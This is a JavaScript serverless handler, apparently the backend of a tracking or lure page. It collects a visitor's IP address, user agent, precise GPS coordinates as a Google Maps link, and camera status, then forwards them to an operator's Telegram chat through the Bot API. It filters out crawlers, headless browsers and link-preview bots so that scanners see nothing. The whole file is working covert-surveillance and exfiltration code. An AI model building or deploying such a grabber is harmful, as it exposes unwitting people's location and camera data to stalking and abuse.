export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const token = process.env.TG_BOT_TOKEN;
  const chatId = process.env.TG_CHAT_ID;
  if (!token || !chatId) return res.status(500).json({ ok: false, error: 'missing env' });

  const data = typeof req.body === 'string' ? JSON.parse(req.body || '{}') : (req.body || {});
  const ua = (req.headers['user-agent'] || data.ua || '-').slice(0, 400);

  if (/HeadlessChrome|bot|crawler|spider|preview|facebookexternalhit|TelegramBot/i.test(ua)) {
    return res.status(200).json({ ok: true, skipped: 'bot' });
  }

  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim()
    || req.headers['x-real-ip']
    || (req.socket && req.socket.remoteAddress)
    || 'unknown';

  const lines = [
    `𖤐 – IP ADDRESS : ${ip}`,
    `𖤐 – UA : ${ua}`,
  ];

  if (data.lat && data.lon) {
    lines.push(`𖤐 – MAPS : https://maps.google.com/?q=${data.lat},${data.lon}`);
    lines.push(`𖤐 – ACC : ${data.acc ? data.acc + 'm' : '-'}`);
  } else if (data.geo && data.geo !== 'denied') {
    lines.push(`𖤐 – MAPS : ${data.geo}${data.code ? ' (' + data.code + ')' : ''}${data.msg ? ' ' + data.msg : ''}`);
  }
  if (data.cam && data.cam !== 'denied') {
    lines.push(`𖤐 – CAM : ${data.cam}${data.name ? ' (' + data.name + ')' : ''}${data.msg ? ' ' + data.msg : ''}`);
  }

  if (lines.length <= 2) {
    return res.status(200).json({ ok: true, skipped: 'no-data' });
  }

  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: lines.join('\n') })
    });
  } catch (e) {}

  return res.status(200).json({ ok: true });
}
